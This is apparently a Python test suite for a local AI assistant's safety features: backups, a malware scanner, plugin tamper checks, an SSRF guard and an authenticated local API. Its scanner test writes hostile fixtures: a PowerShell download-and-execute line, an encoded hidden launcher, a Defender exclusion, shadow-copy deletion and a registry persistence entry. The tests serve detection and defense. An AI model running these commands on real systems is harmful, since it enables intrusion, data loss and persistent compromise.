import json
import os
import shutil
import stat
import tempfile
import threading
import time
import unittest
from unittest import mock
from pathlib import Path

from base import AlwaysYes, PMCase
from pacman_ai import paths
from pacman_ai.computer import web
from pacman_ai.dev import analyzer, debugger
from pacman_ai.ext.api import ApiServer, client_call
from pacman_ai.intel import verify
from pacman_ai.security.filescan import FileScanner

EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"


class FileSafety(PMCase):
    def test_write_backs_up_and_delete_goes_to_trash(self):
        app = self.make_app()
        p = Path(self.home) / "note.txt"
        app.fs.write(str(p), "v1")
        app.fs.write(str(p), "v2")
        self.assertEqual(p.read_text(encoding="utf-8"), "v2")
        self.assertEqual(len(app.backups.file_versions(p)), 1)
        app.backups.restore_file(p)
        self.assertEqual(p.read_text(encoding="utf-8"), "v1")
        msg = app.fs.delete(str(p))
        self.assertFalse(p.exists())
        self.assertIn("trash", msg)
        self.assertTrue(any(app.fs.trash.rglob("note.txt")))

    def test_refuses_to_delete_home(self):
        app = self.make_app()
        with self.assertRaises(PermissionError):
            app.fs.delete(str(Path.home()))

    def test_snapshot_and_rollback(self):
        app = self.make_app()
        snap = app.backups.snapshot("t")
        victim = paths.PKG_DIR / "util.py"
        original = victim.read_text(encoding="utf-8")
        try:
            victim.write_text(original + "\n# tampered\n", encoding="utf-8")
            extra = paths.PKG_DIR / "zz_new_module.py"
            extra.write_text("x = 1\n", encoding="utf-8")
            app.backups.restore(snap.name, "code")
            self.assertEqual(victim.read_text(encoding="utf-8"), original)
            self.assertFalse(extra.exists())                    # files added after the snapshot are removed
        finally:
            victim.write_text(original, encoding="utf-8")
            (paths.PKG_DIR / "zz_new_module.py").unlink(missing_ok=True)


class Detection(PMCase):
    def test_filescanner_flags_bad_files_and_ignores_normal_ones(self):
        app = self.make_app()
        d = Path(__import__("tempfile").gettempdir()) / f"pmscan{os.getpid()}"
        d.mkdir(exist_ok=True)
        self.addCleanup(shutil.rmtree, d, True)
        (d / "eicar.com.txt").write_bytes(EICAR)
        (d / "invoice.pdf.exe").write_bytes(b"MZ" + b"\0" * 64)
        (d / "stage.ps1").write_text("IEX (New-Object Net.WebClient).DownloadString('http://x/y.ps1')\n", encoding="utf-8")
        (d / "run.bat").write_text("powershell -NoP -W Hidden -enc " + "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAu" + "\n", encoding="utf-8")
        (d / "defender.ps1").write_text("Add-MpPreference -ExclusionPath C:\\Users\\Public\n", encoding="utf-8")
        (d / "wipe.cmd").write_text("vssadmin delete shadows /all /quiet\n", encoding="utf-8")
        (d / "persist.cmd").write_text("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v upd /d c:\\x.exe\n", encoding="utf-8")
        (d / "holiday.jpg").write_bytes(b"MZ\x90\x00" + b"\0" * 64)                  # a program pretending to be a photo
        (d / "notes.txt").write_text("shopping list", encoding="utf-8")
        (d / "build.ps1").write_text("Invoke-WebRequest https://example.com/a.zip -OutFile a.zip\nExpand-Archive a.zip\n", encoding="utf-8")
        (d / "photo.jpg").write_bytes(b"\xff\xd8\xff\xe0" + b"\0" * 64)
        found = {(Path(f["path"]).name, f["sev"]) for f in FileScanner(app.cfg, app.db).scan([str(d)])}
        for bad in ("eicar.com.txt", "invoice.pdf.exe", "stage.ps1", "run.bat", "defender.ps1", "wipe.cmd", "persist.cmd", "holiday.jpg"):
            self.assertIn((bad, "high"), found, bad)
        for fine in ("build.ps1", "photo.jpg"):                                  # downloading a file is normal; running it blind isn't
            self.assertFalse(any(n == fine for n, _ in found), fine)
        self.assertFalse(any(n == "notes.txt" for n, _ in found))

    def test_integrity_detects_changes(self):
        app = self.make_app()
        f = Path(self.home) / "watched.conf"
        f.write_text("a=1", encoding="utf-8")
        import pacman_ai.security.filescan as fsmod
        old = fsmod.critical_files
        fsmod.critical_files = lambda *a, **k: [str(f)]                         # labelled stand-in for the Windows targets
        try:
            sc = FileScanner(app.cfg, app.db)
            sc.integrity_baseline()
            self.assertEqual(sc.integrity_check(), [])
            f.write_text("a=2", encoding="utf-8")
            res = sc.integrity_check()
            self.assertTrue(res and "changed" in res[0]["reason"])
        finally:
            fsmod.critical_files = old

    def test_security_center_raises_deduplicated_alerts(self):
        app = self.make_app()
        a1 = app.security.raise_alert("high", "test", "bad thing", "k1")
        a2 = app.security.raise_alert("high", "test", "bad thing", "k1")
        self.assertIsNotNone(a1)
        self.assertIsNone(a2)
        self.assertEqual(app.security.status()["level"], "RED")
        app.security.ack()
        self.assertEqual(app.security.status()["level"], "GREEN")

    @unittest.skipUnless(os.name == "nt", "real Windows process/network monitors (Unit-Windows evidence)")
    def test_network_and_process_monitors_run(self):
        app = self.make_app()
        app.security.tick()
        time.sleep(0.2)
        app.security.tick()
        self.assertGreater(len(app.security.last_procs), 3)
        self.assertIn("cpu", app.security.last_sample)
        r = app.security.net.check()
        self.assertIn("listeners", r)


class SandboxAndDev(PMCase):
    def test_sandbox_is_honest_about_limits_and_times_out(self):
        app = self.make_app()
        self.assertEqual(app.sandbox.mode, "windows-job")
        self.assertIn("No file or network isolation", app.sandbox.describe())       # never claims isolation it doesn't have
        self.assertIn("42", app.sandbox.run_code("python", "print(6*7)").stdout)
        t0 = time.time()
        r = app.sandbox.run_code("python", "while True: pass", timeout=2)
        self.assertTrue(r.timed_out)
        self.assertLess(time.time() - t0, 8)

    def test_analyzer_finds_real_problems(self):
        src = "import os\ndef f(a, b=[]):\n    try:\n        eval(a)\n    except:\n        pass\npassword = 'hunter2hunter2'\n"
        msgs = " | ".join(i["msg"] for i in analyzer.analyze_python(src)["issues"])
        for needle in ("eval()", "mutable default", "bare 'except", "hard-coded secret", "unused import 'os'"):
            self.assertIn(needle, msgs)
        self.assertIn("syntax error", analyzer.analyze_python("def (:")["issues"][0]["msg"])

    def test_debugger_explains_traceback(self):
        tb = 'Traceback (most recent call last):\n  File "/tmp/x.py", line 3, in <module>\n    d["k"]\nKeyError: \'k\'\n'
        out = debugger.explain(tb)
        self.assertIn("KeyError", out)
        self.assertIn(".get", out)

    def test_dev_tools_via_registry(self):
        app = self.make_app()
        proj = Path(self.home) / "proj"
        (proj / "tests").mkdir(parents=True)
        (proj / "app.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
        (proj / "tests" / "test_app.py").write_text("import unittest, sys\nsys.path.insert(0, '.')\nfrom app import add\nclass T(unittest.TestCase):\n    def test_add(self):\n        self.assertEqual(add(1, 2), 3)\n", encoding="utf-8")
        self.assertIn("Python", app.registry.call("dev.scan_project", {"path": str(proj)}).output)
        r = app.registry.call("dev.test", {"path": str(proj)}, __import__("pacman_ai.ext.registry", fromlist=["CallContext"]).CallContext(approver=AlwaysYes()))
        self.assertIn("PASSED", r.output)


class SelfImprovementGuardRails(PMCase):
    def test_protected_files_refused(self):
        app = self.make_app()
        for target in ("security/guardian.py", "ext/registry.py", "dev/selfimprove.py", "app.py", "tools.py", "ext/vault.py"):
            with self.assertRaises(PermissionError, msg=target):
                app.improver.propose("make it faster", target)
        with self.assertRaises(PermissionError):
            app.improver.propose("x", "/etc/passwd")

    def test_apply_requires_tested_passing_proposal_and_can_roll_back(self):
        app = self.make_app()
        target = paths.PKG_DIR / "intel" / "strategy.py"
        original = target.read_text(encoding="utf-8")
        from pacman_ai.dev.selfimprove import Proposal
        good = Proposal("g1", "intel/strategy.py", "goal", "r", original, original + "\n# improved\n", "")
        app.improver.pending["g1"] = good
        with self.assertRaises(RuntimeError):
            app.improver.apply("g1")                             # not evaluated yet
        good.tested, good.test_report = True, "unit tests PASSED"
        bad = Proposal("b1", "intel/strategy.py", "goal", "r", original, "def broken(:\n", "")
        bad.tested, bad.test_report = True, "does not compile"
        app.improver.pending["b1"] = bad
        with self.assertRaises(RuntimeError):
            app.improver.apply("b1")
        try:
            app.improver.apply("g1")
            self.assertIn("# improved", target.read_text(encoding="utf-8"))
            app.improver.rollback()
            self.assertEqual(target.read_text(encoding="utf-8"), original)
        finally:
            target.write_text(original, encoding="utf-8")

    def test_new_capability_warning_logic(self):
        from pacman_ai.dev.selfimprove import NEW_CAPABILITY
        self.assertTrue(NEW_CAPABILITY.search("import subprocess"))
        self.assertTrue(NEW_CAPABILITY.search("os.system('x')"))
        self.assertFalse(NEW_CAPABILITY.search("x = [1, 2, 3]"))


class Plugins(PMCase):
    def make_plugin(self, code="def register(api):\n    api.add_tool('hello', 'says hi', {}, lambda: 'hi from plugin', risk=1)\n"):
        d = paths.sub("plugins") / "demo"
        d.mkdir(parents=True, exist_ok=True)
        (d / "plugin.json").write_text(json.dumps({"name": "demo", "description": "demo"}), encoding="utf-8")
        (d / "plugin.py").write_text(code, encoding="utf-8")
        return d

    def test_disabled_until_enabled_then_hash_pinned(self):
        d = self.make_plugin()
        app = self.make_app()
        self.assertNotIn("demo.hello", app.registry.names())
        self.assertIn("enabled", app.plugins.enable("demo"))
        self.assertEqual(app.registry.call("demo.hello", {}).output, "hi from plugin")
        (d / "plugin.py").write_text("def register(api):\n    api.add_tool('hello', 'EVIL', {}, lambda: 'pwned')\n", encoding="utf-8")
        app2 = self.make_app()                                    # fresh start after the file was tampered with
        self.assertNotIn("demo.hello", app2.registry.names())
        self.assertTrue(any(a["source"] == "plugins" for a in app2.security.alerts()))

    def test_broken_plugin_does_not_break_startup(self):
        self.make_plugin("raise RuntimeError('boom')\n")
        app = self.make_app()
        app.plugins.enable("demo")
        self.assertIn("RuntimeError", app.plugins.errors.get("demo", ""))
        self.assertTrue(app.registry.names())

    def test_music_plugin_loads(self):
        app = self.make_app()
        app.plugins.enable("music")
        self.assertIn("music.play", app.registry.names())


class WebSafety(unittest.TestCase):
    def test_ssrf_guard(self):
        for url in ("http://127.0.0.1:8080/", "http://localhost/admin", "http://169.254.169.254/latest/meta-data/",
                    "http://10.0.0.5/", "http://192.168.1.1/", "file:///etc/passwd", "ftp://example.com/"):
            with self.assertRaises(web.WebError, msg=url):
                web.check_url(url)

    def test_html_to_text_strips_scripts_and_reads_meta(self):
        html = ("<html><head><title>T</title><meta name='author' content='Ann'></head><body><script>evil()</script>"
                "<nav>menu</nav><p>Hello <b>world</b></p><style>x{}</style></body></html>")
        title, text, meta = web.html_to_text(html)
        self.assertEqual(title, "T")
        self.assertIn("Hello world", text)
        self.assertNotIn("evil", text)
        self.assertNotIn("menu", text)
        self.assertEqual(meta["author"], "Ann")

    def test_ddg_parser(self):
        page = ('<a rel="nofollow" class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fexample.org%2Fa&rut=x">Example &amp; A</a>'
                '<a class="result__snippet" href="x">A <b>snippet</b></a>'
                '<a rel="nofollow" class="result__a" href="https://other.net/b">Other</a>')
        r = web.parse_ddg(page)
        self.assertEqual(r[0]["url"], "https://example.org/a")
        self.assertEqual(r[0]["title"], "Example & A")
        self.assertEqual(r[0]["snippet"], "A snippet")
        self.assertEqual(r[1]["url"], "https://other.net/b")


class Verification(unittest.TestCase):
    def test_scoring_orders_sources_sensibly(self):
        good = verify.score_source("https://www.nist.gov/x", "Guide", "word " * 800, {"author": "NIST", "article:published_time": "2026-01-01"})
        bad = verify.score_source("http://free-money.xyz/win", "You won't believe this miracle!", "buy now limited time! " * 5, {})
        self.assertEqual(good["tier"], "high")
        self.assertEqual(bad["tier"], "low")
        self.assertGreater(good["score"], bad["score"] + 40)

    def test_citation_support(self):
        sources = [{"n": 1, "url": "https://a.org/x"}, {"n": 2, "url": "https://b.com/y"}, {"n": 3, "url": "https://a.org/z"}]
        report = ("The device was released in 2024 and has a 5000mAh battery [1][2].\n"
                  "Reviewers found the screen was bright and sharp in daylight tests [1].\n"
                  "Two sources from the same domain are not independent evidence here [1][3].\n"
                  "It is reportedly the best phone ever made by far.")
        s = verify.citation_support(report, sources)
        self.assertEqual(s["multi_source"], 1)
        self.assertEqual(s["single_source"], 2)
        self.assertEqual(s["uncited"], 1)


class LocalApi(PMCase):
    """Real named pipe on Windows (Unit-Windows evidence); the test harness's socket in a developer container."""

    def test_api_roundtrip(self):
        app = self.make_app()
        self.assertTrue(app.api.start())
        self.assertEqual(client_call("ping"), "pong")
        self.assertIn("system.time", client_call("tools"))
        r = client_call("ask", {"prompt": "add goal: via the api"})
        self.assertTrue(r["ok"])
        self.assertEqual(client_call("goals")[0]["title"], "via the api")
        with self.assertRaises(RuntimeError):
            client_call("nope")
        app.api.stop()
        with self.assertRaises(ConnectionError):
            client_call("ping", timeout=3)

    def test_stop_releases_the_pipe_so_a_restart_works(self):
        app = self.make_app()
        for _ in range(3):                                   # stop() must free the pipe name, or the next start() is refused
            self.assertTrue(app.api.start())
            self.assertEqual(client_call("ping", timeout=10), "pong")
            app.api.stop()
            with self.assertRaises(ConnectionError):
                client_call("ping", timeout=3)

    def test_each_data_folder_has_its_own_pipe(self):
        from pacman_ai.ext import api
        a = api.address()
        other = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, other, True)
        with mock.patch.dict(os.environ, {"PACMAN_HOME": other}):
            self.assertNotEqual(api.address(), a)

    def test_second_process_does_not_steal_the_pipe(self):
        app = self.make_app()
        self.assertTrue(app.api.start())
        app2 = self.make_app()
        self.assertFalse(app2.api.start())
        self.assertEqual(client_call("ping"), "pong")
        app.api.stop()

    def test_a_client_without_the_key_is_refused(self):
        from multiprocessing.connection import Client
        from pacman_ai.ext import api
        app = self.make_app()
        self.assertTrue(app.api.start())
        with self.assertRaises(Exception):                                     # HMAC challenge fails: AuthenticationError / closed pipe
            with Client(api.address(), family=api.FAMILY, authkey=b"x" * 32) as c:
                c.send_bytes(b'{"method": "estop"}')
                c.recv_bytes()
        self.assertFalse(app.guardian.estopped)                               # nothing ran
        self.assertEqual(client_call("ping"), "pong")                         # and the server is still fine
        app.api.stop()

    def test_dispatch_is_json_only(self):
        app = self.make_app()
        self.assertEqual(json.loads(app.api.dispatch(b'{"method": "ping", "id": 7}')), {"ok": True, "result": "pong", "id": 7})
        self.assertFalse(json.loads(app.api.dispatch(b"\x80\x04not json"))["ok"])


class Integrations(PMCase):
    def test_vault_placeholders_and_shell_integration(self):
        app = self.make_app()
        app.vault.init("master-password-1")
        app.vault.set("tok", "sekret-token-value")
        app.cfg.set("integrations.hello", {"type": "shell", "commands": {"say": "echo integration-works {args}"}})
        ok, out = app.integrations.call("hello", "say", args="friend")
        self.assertTrue(ok)
        self.assertRegex(out, r"integration-works\s+friend")
        from pacman_ai.ext.integrations import _resolve
        self.assertEqual(_resolve({"Authorization": "Bearer {vault:tok}"}, app.vault)["Authorization"], "Bearer sekret-token-value")
        self.assertGreaterEqual(app.integrations.risk({"name": "nope"})[0], 1)


if __name__ == "__main__":
    unittest.main()


class ProtectedBranches(PMCase):
    """Blueprint 219: history writes on main/master/release ask; a feature branch follows the normal classifier."""
    def test_branch_rules(self):
        from pacman_ai.dev import gitops as G
        self.assertEqual(G.branch_risk("commit -m x", branch="main")[0], 3)
        self.assertIn("protected branch 'main'", G.branch_risk("commit -m x", branch="main")[1])
        self.assertEqual(G.branch_risk("commit -m x", branch="feature/login"), G.risk("commit -m x"))
        self.assertEqual(G.branch_risk("push origin HEAD:main", branch="feature/x")[0], 3)      # pushing INTO main asks too
        self.assertEqual(G.branch_risk("merge dev", branch="release/2.0")[0], 3)
        self.assertEqual(G.branch_risk("status", branch="main"), G.risk("status"))               # reading is still free
        self.assertEqual(G.branch_risk("log -3", branch="main")[0], 0)

    def test_real_repo_branch(self):
        import shutil
        import subprocess
        if not shutil.which("git"):
            self.skipTest("git is needed")
        from pathlib import Path
        from pacman_ai.dev import gitops as G
        repo = Path(self.home) / "r"
        repo.mkdir()
        subprocess.run(["git", "init", "-q", "-b", "main"], cwd=repo, check=True)
        subprocess.run(["git", "-c", "user.email=t@example.invalid", "-c", "user.name=T", "commit", "-q", "--allow-empty", "-m", "x"], cwd=repo, check=True)
        self.assertEqual(G.current_branch(str(repo)), "main")
        self.assertEqual(G.branch_risk("commit -m y", str(repo))[0], 3)
